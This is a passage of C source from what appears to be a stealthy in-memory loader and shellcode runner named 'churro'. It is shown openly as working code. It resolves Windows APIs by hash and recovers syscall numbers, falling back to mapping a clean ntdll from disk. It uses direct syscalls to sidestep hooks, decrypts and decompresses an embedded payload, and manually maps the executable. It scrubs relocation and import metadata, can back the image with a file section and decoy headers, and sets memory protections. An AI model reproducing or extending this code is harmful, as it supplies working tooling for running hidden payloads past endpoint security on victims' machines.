    }
  }
  for (u32 i = 0; i < SYSCALL_COUNT; ++i) {
    if (desc[i].resolved) continue;
    u8 *address = os_export(0, base, config.hashes[syscall_hash_slots[i]], config.hash_iv);
    if (!address || address < base) continue;
    u32 rva = (u32)(address - base), word = 0, trap = 0, format = 0;
    if (recover_service(&direct_zw_table, rva, &word, &trap, &format)) {
      desc[i].service_word = word; desc[i].trap_rva = rva + trap;
      desc[i].stub_format = format; desc[i].resolved = 1; mask |= 1u << i;
    }
  }
  return mask;
}

static int module_full_path(u8 *wanted, struct unicode_string *path) {
  u8 *peb = get_peb();
  if (!peb) return 0;
  u8 *ldr = (u8 *)readptr(peb + (IS_64 ? 0x18 : 0x0c));
  if (!ldr) return 0;
  u8 *head = ldr + (IS_64 ? 0x20 : 0x14), *node = (u8 *)readptr(head);
  for (u32 i = 0; node && node != head && i < 512; ++i) {
    if ((u8 *)readptr(node + (IS_64 ? 0x20 : 0x10)) == wanted) {
      u8 *us = node + (IS_64 ? 0x38 : 0x1c);
      u16 length = read16(us), capacity = read16(us + 2);
      u16 *buffer = (u16 *)readptr(us + 4);
      if (!buffer || !length || length > capacity || (length & 1) || length > 2048) return 0;
      path->length = length; path->capacity = capacity; path->buffer = buffer; return 1;
    }
    node = (u8 *)readptr(node);
  }
  return 0;
}

static void *process_heap(void) {
  u8 *peb = get_peb();
  return peb ? (void *)readptr(peb + (IS_64 ? 0x30 : 0x18)) : 0;
}

struct object_attributes {
  u32 length;
  void *root;
  struct unicode_string *name;
  u32 attributes;
  void *security;
  void *quality;
};
struct io_status { uptr status, information; };

static int open_converted(const u16 *path, rtl_path_fn convert, rtl_free_heap_fn release,
                          void **file) {
  struct unicode_string converted;
  memset(&converted, 0, sizeof(converted));
  void *heap = process_heap();
  if (!heap) return 0;
  if (!convert(path, &converted, 0, 0) || !converted.buffer) {
    if (converted.buffer) release(heap, 0, converted.buffer);
    return 0;
  }
  struct object_attributes object;
  object.length = sizeof(object); object.root = 0; object.name = &converted;
  object.attributes = OBJ_CASE_INSENSITIVE; object.security = 0; object.quality = 0;
  struct io_status io;
  memset(&io, 0, sizeof(io));
  *file = 0;
  i32 status = churro_sc_open(file, GENERIC_READ | SYNCHRONIZE, &object, &io, 1,
                              FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT);
  int released = release(heap, 0, converted.buffer);
  if ((!released || status < 0) && *file) {
    if (churro_sc_close(*file) < 0) return 0;
    *file = 0;
  }
  return status >= 0 && *file && released;
}

static int same_image(u8 *loaded, u8 *clean) {
  u32 ls, lr, ll, cs, cr, cl;
  if (!os_export_directory(loaded, &ls, &lr, &ll) || !os_export_directory(clean, &cs, &cr, &cl) ||
      ls != cs || lr != cr || ll != cl) return 0;
  u32 lnt = read32(loaded + 0x3c), cnt = read32(clean + 0x3c);
  if (read32(loaded + lnt + 8) != read32(clean + cnt + 8) ||
      read32(loaded + lnt + 24 + 64) != read32(clean + cnt + 24 + 64)) return 0;
  const u8 *le = loaded + lr, *ce = clean + cr;
  for (u32 i = 0; i < 7; ++i) if (read32(le + 16 + i * 4) != read32(ce + 16 + i * 4)) return 0;
  return 1;
}

static u8 *map_clean_ntdll(u8 *loaded, rtl_path_fn convert, rtl_free_heap_fn release) {
  struct unicode_string path;
  void *file = 0, *section = 0, *base = 0;
  if (!module_full_path(loaded, &path) || !open_converted(path.buffer, convert, release, &file)) return 0;
  i32 status = churro_sc_create_section(&section, SECTION_ALL_ACCESS, 0, 0, PAGE_READONLY, SEC_IMAGE, file);
  i32 close_status = churro_sc_close(file);
  if (status < 0 || close_status < 0 || !section) {
    if (section) churro_sc_close(section);
    return 0;
  }
  size_t view = 0;
  status = churro_sc_map_view(section, (void *)(uptr)-1, &base, 0, 0, 0, &view, 1, 0, PAGE_READONLY);
  close_status = churro_sc_close(section);
  u32 loaded_size, loaded_rva, loaded_len;
  if (status < 0 || close_status < 0 || !base ||
      !os_export_directory(loaded, &loaded_size, &loaded_rva, &loaded_len) || view < loaded_size) {
    if (base) churro_sc_unmap_view((void *)(uptr)-1, base);
    return 0;
  }
  if (!same_image(loaded, base)) {
    churro_sc_unmap_view((void *)(uptr)-1, base); return 0;
  }
  return base;
}

#if defined(__aarch64__)
static u8 *arm64_syscall_stub(u32 index) {
  switch (index) {
    case 0: return (u8 *)churro_sc_alloc;
    case 1: return (u8 *)churro_sc_free;
    case 2: return (u8 *)churro_sc_protect;
    case 3: return (u8 *)churro_sc_flush;
    case 4: return (u8 *)churro_sc_open;
    case 5: return (u8 *)churro_sc_close;
    case 6: return (u8 *)churro_sc_create_section;
    case 7: return (u8 *)churro_sc_map_view;
    default: return (u8 *)churro_sc_unmap_view;
  }
}
static int publish_arm64_syscalls(void) {
  u8 *start = arm64_syscall_stub(0), *end = start + 8;
  for (u32 i = 0; i < SYSCALL_COUNT; ++i) {
    u8 *stub = arm64_syscall_stub(i);
    if (!churro_syscall_descs[i].resolved || churro_syscall_descs[i].service_word > 0xffff ||
        ((uptr)stub & 3)) return 0;
    write32(stub, 0xd4000001u | (churro_syscall_descs[i].service_word << 5));
    if (stub < start) start = stub;
    if (stub + 8 > end) end = stub + 8;
  }
  cache_sync(start, end);
  return churro_sc_flush((void *)(uptr)-1, start, (size_t)(end - start)) >= 0;
}
#else
static int publish_arm64_syscalls(void) { return 1; }
#endif

static rtl_path_fn direct_rtl_path STATE_ATTRIBUTES;
static rtl_free_heap_fn direct_rtl_free_heap STATE_ATTRIBUTES;

static void *WINCALL direct_alloc(void *base, size_t size, u32 type, u32 protection) {
  size_t region = size;
  if (churro_sc_alloc((void *)(uptr)-1, &base, 0, &region, type, protection) < 0) return 0;
  return base;
}
static i32 WINCALL direct_free(void *base, size_t size, u32 type) {
  size_t region = size;
  return churro_sc_free((void *)(uptr)-1, &base, &region, type) >= 0;
}
static i32 WINCALL direct_protect(void *base, size_t size, u32 protection, u32 *old) {
  size_t region = size;
  return churro_sc_protect((void *)(uptr)-1, &base, &region, protection, old) >= 0;
}
static i32 WINCALL direct_flush(void *process, const void *base, size_t size) {
  return churro_sc_flush(process, base, size) >= 0;
}
static void *WINCALL direct_create_file(const u16 *path, u32 access, u32 share, void *security,
                                        u32 disposition, u32 options, void *template) {
  (void)access; (void)share; (void)security; (void)disposition; (void)options; (void)template;
  void *file = 0;
  if (!open_converted(path, direct_rtl_path, direct_rtl_free_heap, &file)) return (void *)(uptr)-1;
  return file;
}
static i32 WINCALL direct_close(void *handle) { return churro_sc_close(handle) >= 0; }

static int direct_bootstrap(struct api *a, u8 *ntdll, rtl_path_fn convert, rtl_free_heap_fn release) {
  memset(churro_syscall_descs, 0, sizeof(churro_syscall_descs));
  u32 mask = resolve_services(ntdll, churro_syscall_descs);
  const u32 bootstrap_services = (1u << 4) | (1u << 5) | (1u << 6) | (1u << 7) | (1u << 8);
  if (mask != (1u << SYSCALL_COUNT) - 1) {
    if ((mask & bootstrap_services) != bootstrap_services) return 0;
#if defined(__aarch64__)
    for (u32 i = 0; i < SYSCALL_COUNT; ++i) if (churro_syscall_descs[i].resolved) {
      if (churro_syscall_descs[i].service_word > 0xffff) return 0;
      write32(arm64_syscall_stub(i), 0xd4000001u | (churro_syscall_descs[i].service_word << 5));
    }
    cache_sync(arm64_syscall_stub(0), arm64_syscall_stub(SYSCALL_COUNT - 1) + 8);
#endif
    u8 *clean = map_clean_ntdll(ntdll, convert, release);
    if (!clean) return 0;
    struct syscall_desc recovered[SYSCALL_COUNT];
    memset(recovered, 0, sizeof(recovered));
    u32 clean_mask = resolve_services(clean, recovered);
    if (clean_mask != (1u << SYSCALL_COUNT) - 1) {
      churro_sc_unmap_view((void *)(uptr)-1, clean); return 0;
    }
    for (u32 i = 0; i < SYSCALL_COUNT; ++i) if (churro_syscall_descs[i].resolved) {
#if defined(__i386__)
      if ((churro_syscall_descs[i].service_word & 0xffff) != (recovered[i].service_word & 0xffff)) {
#else
      if (churro_syscall_descs[i].service_word != recovered[i].service_word) {
#endif
        churro_sc_unmap_view((void *)(uptr)-1, clean); return 0;
      }
    }
    memcpy(churro_syscall_descs, recovered, sizeof(churro_syscall_descs));
    if (churro_sc_unmap_view((void *)(uptr)-1, clean) < 0) return 0;
  }
  if (!publish_arm64_syscalls()) return 0;
  direct_rtl_path = convert; direct_rtl_free_heap = release;
  a->alloc = direct_alloc; a->free = direct_free; a->protect = direct_protect;
#if !defined(CHURRO_TEST) && defined(__i386__)
  __asm__("leal churro_sc_protect@GOTOFF(%%ebx), %0" : "=r"(a->protect_native));
  __asm__("leal churro_sc_create_section@GOTOFF(%%ebx), %0" : "=r"(a->create_section));
  __asm__("leal churro_sc_map_view@GOTOFF(%%ebx), %0" : "=r"(a->map_view));
  __asm__("leal churro_sc_unmap_view@GOTOFF(%%ebx), %0" : "=r"(a->unmap_view));
#else
  a->protect_native = churro_sc_protect;
  a->create_section = churro_sc_create_section;
  a->map_view = churro_sc_map_view;
  a->unmap_view = churro_sc_unmap_view;
#endif
  a->flush = direct_flush; a->create_file = direct_create_file; a->close = direct_close;
  return 1;
}

static void *get_proc(struct api *a, void *module, const char *name, u32 length, u32 ordinal) {
  struct ansi_string s;
  s.length = (u16)length; s.capacity = (u16)(length + 1); s.buffer = (char *)name;
  void *address = 0;
  if (a->proc(module, name ? &s : 0, ordinal, &address) < 0) return 0;
  return address;
}
static int utf16_from_utf8(const volatile u8 *name, u32 length, u16 *wide, u32 capacity, u32 *units) {
  u32 pos = 0, out = 0;
  while (pos < length) {
    u8 a = name[pos++];
    u32 cp = a, need = 0, minimum = 0;
    if (a >= 0xc2 && a <= 0xdf) { need = 1; minimum = 0x80; cp = a & 0x1f; }
    else if (a >= 0xe0 && a <= 0xef) { need = 2; minimum = 0x800; cp = a & 0x0f; }
    else if (a >= 0xf0 && a <= 0xf4) { need = 3; minimum = 0x10000; cp = a & 0x07; }
    else if (a >= 0x80) return 0;
    if (pos + need > length) return 0;
    for (u32 i = 0; i < need; ++i) {
      u8 c = name[pos++];
      if ((c & 0xc0) != 0x80) return 0;
      cp = (cp << 6) | (c & 0x3f);
    }
    if (cp < minimum || cp > 0x10ffff || (cp >= 0xd800 && cp <= 0xdfff)) return 0;
    if (cp == 0 && pos != length) return 0;
    if (cp < 0x10000) {
      if (out >= capacity) return 0;
      wide[out++] = (u16)cp;
    } else {
      if (out + 1 >= capacity) return 0;
      cp -= 0x10000;
      wide[out++] = (u16)(0xd800 + (cp >> 10));
      wide[out++] = (u16)(0xdc00 + (cp & 0x3ff));
    }
  }
  if (out >= capacity) return 0;
  wide[out] = 0; *units = out;
  return 1;
}
static void *load_module(struct api *a, const volatile u8 *name, u32 length) {
  u16 wide[512];
  u32 units;
  if (!length || !utf16_from_utf8(name, length, wide, 512, &units)) return 0;
  struct unicode_string s;
  s.length = (u16)(units * 2); s.capacity = (u16)((units + 1) * 2); s.buffer = wide;
  void *module = 0;
  if (a->load(0, 0, &s, &module) < 0) return 0;
  return module;
}
#define RESOLVE(a, module, field, type, index) \
  (a)->field = (type)os_export((a), (module), config.hashes[index], config.hash_iv)

static int bootstrap(struct api *a) {
  memset(a, 0, sizeof(*a));
  u8 *ntdll = find_os_module(config.hashes[0], config.hash_iv);
  if (!ntdll) return 0;
  a->load = (ldr_load_fn)os_export(0, ntdll, config.hashes[2], config.hash_iv);
  a->proc = (ldr_proc_fn)os_export(0, ntdll, config.hashes[3], config.hash_iv);
  a->unload = (ldr_unload_fn)os_export(0, ntdll, config.hashes[4], config.hash_iv);
  if (!a->load || !a->proc || !a->unload) return 0;
#if IS_64
  RESOLVE(a, ntdll, add_table, add_table_fn, 9);
  RESOLVE(a, ntdll, delete_table, delete_table_fn, 10);
  if (!a->add_table || !a->delete_table) return 0;
#endif
  if (config.flags & 512) {
    rtl_path_fn convert = (rtl_path_fn)os_export(a, ntdll, config.hashes[1], config.hash_iv);
    rtl_free_heap_fn release = (rtl_free_heap_fn)os_export(a, ntdll, config.hashes[7], config.hash_iv);
    return convert && release && direct_bootstrap(a, ntdll, convert, release);
  }
  void *kernel = find_os_module(config.hashes[1], config.hash_iv);
  if (!kernel) {
    kernel = load_module(a, (const u8 *)"kernel32.dll", 12);
    a->kernel_ref = kernel;
  }
  if (!kernel) return 0;
  RESOLVE(a, kernel, alloc, alloc_fn, 5);
  RESOLVE(a, kernel, free, free_fn, 6);
  RESOLVE(a, kernel, protect, protect_fn, 7);
  RESOLVE(a, kernel, flush, flush_fn, 8);
  RESOLVE(a, ntdll, create_section, create_section_fn, 11);
  RESOLVE(a, ntdll, map_view, map_view_fn, 12);
  RESOLVE(a, ntdll, unmap_view, unmap_view_fn, 13);
  RESOLVE(a, kernel, create_file, create_file_fn, 14);
  RESOLVE(a, kernel, close, close_fn, 15);
  a->protect_native = (protect_native_fn)os_export(a, ntdll, config.hashes[16], config.hash_iv);
  return a->alloc && a->free && a->protect && a->flush && a->create_section &&
         a->map_view && a->unmap_view && a->create_file && a->close && a->protect_native;
}

/* Bounded aPLib stream decoder. Token semantics follow the sibling projects'
 * internal/aplib/depack.go; no proprietary aPLib compressor code is embedded. */
struct bits { const u8 *src; u32 size, pos, tag, left; int failed; };
static u32 byte(struct bits *b) {
  if (b->pos == b->size) { b->failed = 1; return 0; }
  return b->src[b->pos++];
}
static u32 bit(struct bits *b) {
  if (!b->left) { b->tag = byte(b); b->left = 8; }
  u32 v = b->tag >> 7; b->tag = (b->tag << 1) & 255; --b->left;
  return v;
}
static u32 gamma(struct bits *b) {
  u32 n = 1;
  do {
    if (n >= 0x80000000u) { b->failed = 1; return 0; }
    n = (n << 1) | bit(b);
    if (b->failed) return 0;
  } while (bit(b));
  return n;
}
static int match(u8 *dst, u32 size, u32 *pos, u32 off, u32 len) {
  if (!off || off > *pos || len > size - *pos) return 0;
  for (u32 i = 0; i < len; ++i) { dst[*pos] = dst[*pos - off]; ++*pos; }
  return 1;
}
static int depack(const u8 *src, u32 size, u8 *dst, u32 length) {
  if (!size || !length) return 0;
  struct bits b = {src, size, 1, 0, 0, 0};
  u32 pos = 1, previous = 0, lwm = 0;
  dst[0] = src[0];
  while (!b.failed) {
    if (!bit(&b)) {
      u32 v = byte(&b);
      if (b.failed || pos == length) return 0;
      dst[pos++] = (u8)v; lwm = 0;
    } else if (!bit(&b)) {
      u32 off = gamma(&b), len;
      if (!lwm && off == 2) { off = previous; len = gamma(&b); }
      else {
        u32 bias = lwm ? 2 : 3;
        if (b.failed || off < bias || off - bias > 0xffffff) return 0;
        off = ((off - bias) << 8) | byte(&b); len = gamma(&b);
        u32 extra = (off >= 32000) + (off >= 1280) + (off < 128 ? 2 : 0);
        if (len > 0xffffffffu - extra) return 0;
        len += extra; previous = off;
      }
      if (b.failed || !match(dst, length, &pos, off, len)) return 0;
      lwm = 1;
    } else if (!bit(&b)) {
      u32 v = byte(&b), off = v >> 1;
      if (b.failed) return 0;
      if (!off) return pos == length && b.pos == size;
      if (!match(dst, length, &pos, off, 2 + (v & 1))) return 0;
      previous = off; lwm = 1;
    } else {
      u32 off = 0;
      for (u32 i = 0; i < 4; ++i) off = (off << 1) | bit(&b);
      if (b.failed || pos == length || off > pos) return 0;
      dst[pos] = off ? dst[pos - off] : 0; ++pos; lwm = 0;
    }
  }
  return 0;
}
DEPACK_ATTRIBUTES
static u32 crc32(const u8 *b, u32 len) {
  u32 crc = 0xffffffffu;
  for (u32 i = 0; i < len; ++i) {
    crc ^= b[i];
    for (u32 j = 0; j < 8; ++j) crc = (crc >> 1) ^ (0xedb88320u & (0u - (crc & 1)));
  }
  return ~crc;
}
CIPHER_ATTRIBUTES
static void payload_block(const volatile u8 *key, u8 *block) {
  u32 w[4] = {read32(block), read32(block + 4), read32(block + 8), read32(block + 12)};
  u32 k[4] = {read32(key), read32(key + 4), read32(key + 8), read32(key + 12)};
  for (u32 i = 0; i < 4; ++i) w[i] ^= k[i];
  for (u32 i = 0; i < 20; ++i) {
    w[0] += w[1]; w[1] = rotate_left(w[1], 4) ^ w[0];
    w[2] += w[3]; w[3] = rotate_left(w[3], 4) ^ w[2];
    w[2] += w[1]; w[0] = rotate_right(w[0], 16) + w[3];
    w[3] = rotate_left(w[3], 23) ^ w[0];
    w[1] = rotate_right(w[1], 22) ^ w[2]; w[2] = rotate_left(w[2], 11);
  }
  for (u32 i = 0; i < 4; ++i) write32(block + i * 4, w[i] ^ k[i]);
}
CIPHER_ATTRIBUTES
static void payload_crypt(const volatile u8 *key, const volatile u8 *initial, u8 *data, u32 length) {
  u8 counter[16], stream[16];
  for (u32 i = 0; i < 16; ++i) counter[i] = initial[i];
  while (length) {
    for (u32 i = 0; i < 16; ++i) stream[i] = counter[i];
    payload_block(key, stream);
    u32 n = length < 16 ? length : 16;
    for (u32 i = 0; i < n; ++i) { *data ^= stream[i]; ++data; }
    length -= n;
    for (u32 i = 16; i-- > 0;) if (++counter[i]) break;
  }
}
DEPACK_ATTRIBUTES
static int depack_ap32(const u8 *src, u32 size, u8 *dst, u32 length) {
  if (size < 24 || read32(src) != 0x32335041 || read32(src + 16) != length) return 0;
  u32 header = read32(src + 4), packed = read32(src + 8);
  if (header < 24 || header > size || packed != size - header ||
      crc32(src + header, packed) != read32(src + 12)) return 0;
  return depack(src + header, packed, dst, length) && crc32(dst, length) == read32(src + 20);
}

struct pe {
  const u8 *raw, *sections;
  u32 raw_size, image_size, headers, entry, section_count, directories;
  const u8 *data_dirs;
  u8 directory_storage[128];
  u64 preferred_base;
};
struct load_context {
  struct api a;
  struct pe p;
  u8 *image, *function_table, *loader_table, *native_module, *section_headers;
  void **modules;
  u32 count, active;
};
STATE_ATTRIBUTES static struct load_context context;
#if IS_64
extern u8 churro_pdata_start[], churro_pdata_end[] __attribute__((visibility("hidden")));
#endif
MAIN_ATTRIBUTES
static int parse_pe(const u8 *raw, u32 len, struct pe *p) {
  if (len < 64 || read16(raw) != 0x5a4d) return 0;
  u32 nt = read32(raw + 0x3c);
  if (!in_range(nt, 24, len) || read32(raw + nt) != 0x4550 ||
      read16(raw + nt + 4) != TARGET_MACHINE || !(read16(raw + nt + 22) & 0x2000)) return 0;
  u32 count = read16(raw + nt + 6), optlen = read16(raw + nt + 20), optoff = nt + 24;
  u32 diroff = IS_64 ? 112 : 96;
  if (!count || count > 96 || !in_range(optoff, optlen, len) || optlen < diroff ||
      !in_range(optoff + optlen, count * 40, len)) return 0;
  const u8 *opt = raw + optoff;
  if (read16(opt) != (IS_64 ? 0x20b : 0x10b)) return 0;
  u32 size = read32(opt + 56), headers = read32(opt + 60), align = read32(opt + 32);
  u32 ndirs = read32(opt + diroff - 4);
  if (!size || size > MAX_IMAGE || (size & 4095) || align < 4096 || (align & (align - 1)) ||
      !headers || headers > len || headers > size || optoff + optlen + count * 40 > headers ||
      ndirs > 16 || ndirs > (optlen - diroff) / 8) return 0;
  const u8 *sections = raw + optoff + optlen;
  for (u32 i = 0; i < count; ++i) {
    const u8 *s = sections + i * 40;
    u32 virt = read32(s + 8), rva = read32(s + 12), nraw = read32(s + 16), off = read32(s + 20);
    u32 span = virt > nraw ? virt : nraw;
    if ((rva & (align - 1)) || rva < headers || !in_range(rva, span, size) ||
        (nraw && !in_range(off, nraw, len))) return 0;
    for (u32 j = 0; j < i; ++j) {
      const u8 *s2 = sections + j * 40;
      u32 v2 = read32(s2 + 8), r2 = read32(s2 + 12), n2 = read32(s2 + 16);
      if (n2 > v2) v2 = n2;
      if (span && v2 && rva < r2 + v2 && r2 < rva + span) return 0;
    }
  }
  p->raw = raw; p->raw_size = len; p->sections = sections; p->section_count = count;
  p->image_size = size; p->headers = headers; p->entry = read32(opt + 16);
  p->preferred_base = IS_64 ? read64(opt + 24) : read32(opt + 28);
  memset(p->directory_storage, 0, sizeof(p->directory_storage));
  memcpy(p->directory_storage, opt + diroff, ndirs * 8);
  p->data_dirs = p->directory_storage; p->directories = ndirs;
  if (p->entry >= size) return 0;
  /* Managed images and hybrid ARM64EC/ARM64X images are not this format. */
  if (read32(p->data_dirs + 14 * 8) || read32(p->data_dirs + 14 * 8 + 4)) return 0;
  for (u32 i = 0; i < 16; ++i) {
    if (i == 4) continue; /* certificate directory addresses the file */
    u32 rva = read32(p->data_dirs + i * 8), n = read32(p->data_dirs + i * 8 + 4);
    if ((!rva && n) || (rva && !n && i != 8) || (rva && !in_range(rva, n, size))) return 0;
  }
  return 1;
}
MAIN_ATTRIBUTES
static int executable(const struct pe *p, u32 rva) {
  for (u32 i = 0; i < p->section_count; ++i) {
    const u8 *s = p->sections + i * 40;
    u32 off = read32(s + 12), len = read32(s + 8), raw = read32(s + 16);
    if (raw > len) len = raw;
    if (rva >= off && rva - off < len) return !!(read32(s + 36) & 0x20000000u);
  }
  return 0;
}
MAIN_ATTRIBUTES
static int relocate(u8 *image, const struct pe *p) {
  uptr delta = (uptr)image - (uptr)p->preferred_base;
  if (!delta) return 1;
  u32 rva = read32(p->data_dirs + 5 * 8), len = read32(p->data_dirs + 5 * 8 + 4);
  if (!rva || !len) return 0;
  u32 pos = 0;
  while (pos < len) {
    if (len - pos < 8) return 0;
    u32 page = read32(image + rva + pos), block = read32(image + rva + pos + 4);
    if (block < 8 || (block & 1) || block > len - pos || page >= p->image_size) return 0;
    for (u32 i = 8; i < block; i += 2) {
      u32 item = read16(image + rva + pos + i), type = item >> 12, offset = item & 4095;
      if (!type) continue;
      if (page > 0xffffffffu - offset) return 0;
      u32 at = page + offset;
      if (IS_64 && type == 10) {
        if (!in_range(at, 8, p->image_size)) return 0;
        write64(image + at, read64(image + at) + delta);
      } else if (!IS_64 && type == 3) {
        if (!in_range(at, 4, p->image_size)) return 0;
        write32(image + at, read32(image + at) + (u32)delta);
      } else return 0;
    }
    pos += block;
  }
  return 1;
}
static int import_thunks(struct api *a, u8 *image, u32 size, void *module, u32 lookup, u32 iat) {
  for (u32 i = 0; i < size / sizeof(uptr); ++i) {
    if (!in_range(lookup, sizeof(uptr), size) || !in_range(iat, sizeof(uptr), size)) return 0;
    uptr value = readptr(image + lookup);
    if (!value) return 1;
    void *proc;
    if (value & ((uptr)1 << (sizeof(uptr) * 8 - 1))) {
      if ((value & ~((uptr)1 << (sizeof(uptr) * 8 - 1))) > 65535) return 0;
      proc = get_proc(a, module, 0, 0, (u32)value & 65535);
    } else {
      if (value > 0xffffffffu || !in_range((u32)value, 3, size)) return 0;
      u32 len;
      if (!string_len(image, size, (u32)value + 2, 65535, &len) || !len) return 0;
      proc = get_proc(a, module, (char *)image + value + 2, len, 0);
    }
    if (!proc) return 0;
    writeptr(image + iat, (uptr)proc);
    lookup += sizeof(uptr); iat += sizeof(uptr);
  }
  return 0;
}
MAIN_ATTRIBUTES
static int imports(struct api *a, u8 *image, const struct pe *p, void **modules, u32 *count, int delay) {
  u32 index = delay ? 13 : 1, step = delay ? 32 : 20;
  u32 rva = read32(p->data_dirs + index * 8), size = read32(p->data_dirs + index * 8 + 4);
  if (!rva) return 1;
  for (u32 pos = 0; pos <= size && size - pos >= step; pos += step) {
    u8 *d = image + rva + pos;
    u32 name = read32(d + (delay ? 4 : 12));
    u32 iat = read32(d + (delay ? 12 : 16)), lookup = read32(d + (delay ? 16 : 0));
    if (!name && !iat && !lookup) {
      for (u32 i = 0; i < step; ++i) if (d[i]) return 0;
      return 1;
    }
    if (!name || !iat || *count >= MAX_MODULES || (delay && read32(d) != 1)) return 0;
    if (!lookup) lookup = iat;
    u32 len;
    if (!string_len(image, p->image_size, name, 512, &len)) return 0;
    void *module = load_module(a, image + name, len);
    if (!module) return 0;
    modules[(*count)++] = module;
    if (!import_thunks(a, image, p->image_size, module, lookup, iat)) return 0;
    if (delay && read32(d + 8)) {
      u32 slot = read32(d + 8);
      if (!in_range(slot, sizeof(uptr), p->image_size)) return 0;
      writeptr(image + slot, (uptr)module);
    }
  }
  return 0;
}

MAIN_ATTRIBUTES
static int metadata_protect(struct api *a, u8 *base, size_t size, u32 protection, u32 *old) {
  return a->protect(base, size, protection, old) != 0;
}

/* Once imports have resolved, a separate lookup thunk array is dead weight;
 * the IAT remains live and must never be scrubbed. Native delay imports retain
 * their lookup array until Windows resolves them on first use. */
MAIN_ATTRIBUTES
static int scrub_lookup_thunks(struct api *a, u8 *image, u32 size, u32 lookup, u32 iat) {
  if (!lookup || lookup == iat) return 1;
  u32 start = lookup;
  for (u32 i = 0; i < size / sizeof(uptr); ++i) {
    if (!in_range(lookup, sizeof(uptr), size)) return 0;
    uptr value = readptr(image + lookup);
    lookup += sizeof(uptr);
    if (!value) break;
  }
  u32 old;
  if (!metadata_protect(a, image + start, lookup - start, PAGE_READWRITE, &old)) return 0;
  for (u32 at = start; at < lookup; at += sizeof(uptr)) writeptr(image + at, 0);
  return metadata_protect(a, image + start, lookup - start, old, &old);
}

MAIN_ATTRIBUTES
static int scrub_import_lookups(struct api *a, u8 *image, const struct pe *p, int delay) {
  u32 index = delay ? 13 : 1, step = delay ? 32 : 20;
  u32 rva = read32(p->data_dirs + index * 8), size = read32(p->data_dirs + index * 8 + 4);
  if (!rva) return 1;
  for (u32 pos = 0; pos <= size && size - pos >= step; pos += step) {
    u8 *d = image + rva + pos;
    u32 name = read32(d + (delay ? 4 : 12));
    u32 iat = read32(d + (delay ? 12 : 16)), lookup = read32(d + (delay ? 16 : 0));
    if (!name && !iat && !lookup) return 1;
    if (!scrub_lookup_thunks(a, image, p->image_size, lookup, iat)) return 0;
  }
  return 1;
}

MAIN_ATTRIBUTES
static u32 scrub_metadata(struct api *a, u8 *image, const struct pe *p, int native) {
  u32 rva = read32(p->data_dirs + 5 * 8), len = read32(p->data_dirs + 5 * 8 + 4);
  if (rva && len) {
    u32 old;
    if (!metadata_protect(a, image + rva, len, PAGE_READWRITE, &old)) return PROTECTION;
    memset(image + rva, 0, len);
    if (!metadata_protect(a, image + rva, len, native ? PAGE_READONLY : old, &old)) return PROTECTION;
  }
  if (!scrub_import_lookups(a, image, p, 0) || (!native && !scrub_import_lookups(a, image, p, 1))) return IMPORTS;
  return OK;
}

MAIN_ATTRIBUTES
static i32 protect_view(struct api *a, u8 *base, size_t size, u32 protection) {
  u32 old;
  return a->protect_native((void *)(uptr)-1, (void **)&base, &size, protection, &old);
}
MAIN_ATTRIBUTES
static u32 protect_image(struct api *a, u8 *image, const struct pe *p) {
  if (protect_view(a, image, p->image_size, PAGE_NOACCESS) < 0) return PROTECTION;
  if (protect_view(a, image, p->headers, PAGE_READONLY) < 0) return PROTECTION;
  for (u32 i = 0; i < p->section_count; ++i) {
    const u8 *s = p->sections + i * 40;
    u32 rva = read32(s + 12), len = read32(s + 8), raw = read32(s + 16), flags = read32(s + 36);
    if (raw > len) len = raw;
    if (!len) continue;
    if (i + 1 < p->section_count) len = read32(s + 40 + 12) - rva;
    else len = p->image_size - rva;
    u32 protection;
    if (flags & 0x20000000u) protection = (flags & 0x80000000u) ? PAGE_EXECUTE_READWRITE :
                                             (flags & 0x40000000u) ? PAGE_EXECUTE_READ : PAGE_EXECUTE;
    else protection = (flags & 0x80000000u) ? PAGE_READWRITE :
                           (flags & 0x40000000u) ? PAGE_READONLY : PAGE_NOACCESS;
    if (protect_view(a, image + rva, len, protection) < 0) return PROTECTION;
  }
  return a->flush((void *)(uptr)-1, image, p->image_size) ? 0 : PROTECTION;
}
MAIN_ATTRIBUTES
static int section_image(struct api *a, const struct pe *p, void **section, u8 **image, u8 **decoy_headers) {
  void *file = 0;
  i64 size = p->image_size, *sizep = &size;
  u32 protection = PAGE_EXECUTE_READWRITE, flags = SEC_COMMIT;
  if (config.flags & 8) {
    u16 path[260];
    u32 path_len, units;
    if (!string_len(config.path, sizeof(config.path), 0, sizeof(config.path), &path_len) ||
        !utf16_from_utf8(config.path, path_len, path, 260, &units)) return 0;
    file = a->create_file(path, GENERIC_READ, 1, 0, OPEN_EXISTING, 0, 0);
    if (!file || file == (void *)(uptr)-1) return 0;
    sizep = 0; protection = PAGE_READONLY; flags = SEC_IMAGE;
  }
  i32 status = a->create_section(section, SECTION_ALL_ACCESS, 0, sizep, protection, flags, file);
  if (file) a->close(file);
  if (status < 0 || !*section) return 0;
  size_t view = 0;
  status = a->map_view(*section, (void *)(uptr)-1, (void **)image, 0, 0, 0, &view, 1, 0,
                       (config.flags & 8) ? PAGE_READWRITE : PAGE_EXECUTE_READWRITE);
  if (status < 0 || view < p->image_size) return 0;
  if (config.flags & 8) {
    u32 old;
    if (!a->protect(*image, view, PAGE_READWRITE, &old)) return 0;
    if (config.flags & 4) {
      *decoy_headers = a->alloc(0, p->headers, MEM_COMMIT_RESERVE, PAGE_READWRITE);
      if (!*decoy_headers) return 0;
      memcpy(*decoy_headers, *image, p->headers);
    }
    memset(*image, 0, p->image_size);
  }
  return 1;
}
MAIN_ATTRIBUTES
static int tls_callbacks(u8 *image, const struct pe *p, u32 reason) {
  u32 rva = read32(p->data_dirs + 9 * 8), len = read32(p->data_dirs + 9 * 8 + 4);
  if (!rva) return 1;
  if (len < (IS_64 ? 40u : 24u)) return 0;
  uptr callbacks = readptr(image + rva + sizeof(uptr) * 3);
  if (!callbacks) return 1;
  if (callbacks < (uptr)image || callbacks - (uptr)image >= p->image_size) return 0;
  u32 offset = (u32)(callbacks - (uptr)image);
  for (u32 i = 0; i < 1024; ++i, offset += sizeof(uptr)) {
    if (!in_range(offset, sizeof(uptr), p->image_size)) return 0;
    uptr address = readptr(image + offset);
    if (!address) return 1;
    if (address < (uptr)image || address - (uptr)image >= p->image_size ||
        !executable(p, (u32)(address - (uptr)image))) return 0;
    ((tls_fn)address)(image, reason, 0);
  }
  return 0;
}

/* Keep a stable resident unload entry in the layout. Context-aware cleanup can
 * use this ABI without changing the descriptor or shellcode runner. */
RESIDENT_ATTRIBUTES
u32 ENTRY_ABI churro_unload(void) {
